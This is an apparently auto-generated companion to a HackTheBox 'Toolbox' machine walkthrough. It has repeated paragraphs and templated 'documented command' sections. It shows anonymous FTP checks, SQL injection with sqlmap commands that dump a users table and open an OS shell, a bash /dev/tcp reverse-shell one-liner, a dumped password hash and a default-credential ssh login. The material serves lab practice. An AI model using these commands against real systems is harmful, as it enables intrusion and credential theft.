# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-48F31701E8633A08`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Toolbox/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Toolbox/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, port scan and web-content enumerate 21/tcp ftp ftp-anon: Anonymous FTP login allowed 22/tcp ssh 135/tcp msrpc 5985/tcp http 47001/tcp http Firstly, we can check the ftp with anonymous user. Secondly, we have got so many ports for http service, so we guess this machine would have other virtual hosts or sub-domains. From https://admin.megalogistic.com/ There is a login page and we have get some error messages when we test the sql injection. In this place we can found the password would md5 encode. Then we can use hashcat to crack the md5 hash, but sadly we can not crack it. So let's try to exec the command by using the sqlmap: sqlmap -r sql.request --force-ssl --batch --os-shell Then we just need to make the reverse shell bash -c "bash -i >& /dev/tcp/{target_ip}/443 0>&1" Then we can get the user shell. We can get a truth: this would be a container or docker. ssh docker@{target_ip} pass

## Concept

1, port scan and web-content enumerate 21/tcp ftp ftp-anon: Anonymous FTP login allowed 22/tcp ssh 135/tcp msrpc 5985/tcp http 47001/tcp http Firstly, we can check the ftp with anonymous user. Secondly, we have got so many ports for http service, so we guess this machine would have other virtual hosts or sub-domains. From https://admin.megalogistic.com/ There is a login page and we have get some error messages when we test the sql injection. In this place we can found the password would md5 encode. Then we can use hashcat to crack the md5 hash, but sadly we can not crack it. So let's try to exec the command by using the sqlmap: sqlmap -r sql.request --force-ssl --batch --os-shell Then we just need to make the reverse shell bash -c "bash -i >& /dev/tcp/{target_ip}/443 0>&1" Then we can get the user shell. We can get a truth: this would be a container or docker. ssh docker@{target_ip} pass

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

sqlmap, python, file, hashcat, docker, smbclient

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
ssl-cert: Subject: commonName=admin.megalogistic.com/organizationName=MegaLogistic Ltd/stateOrProvinceName=Some-State/countryName=GR

So there would a sub-domain: admin.megalogistic.com

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -L {target_ip}

Password for [WORKGROUP\wither]:
session setup failed: NT_STATUS_ACCESS_DENIED

There would need the creds.
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
file docker-toolbox.exe

docker-toolbox.exe: PE32 executable (GUI) Intel 80386, for MS Windows, 8 sections
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
**Warning**: pg_query(): Query failed: ERROR: unterminated quoted string at or near "'admin'');" LINE 1: ...users WHERE username = 'admin' AND password = md5('admin''); ^ in **/var/www/admin/index.php** on line **10**

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

```bash
sqlmap -r sql.request --force-ssl --batch --dbs

sqlmap -r login.request --force-ssl --batch -D public --tables

sqlmap -r login.request --force-ssl --batch -D public -T users --dump

+----------------------------------+----------+
| password                         | username |
+----------------------------------+----------+
| 4a100a85cb5ca3616dcf137918550815 | admin    |
+----------------------------------+----------+
```

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
python3 -c 'import pty;pty.spawn("bash")'
^Z
stty raw -echo; fg
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Toolbox/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Toolbox/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
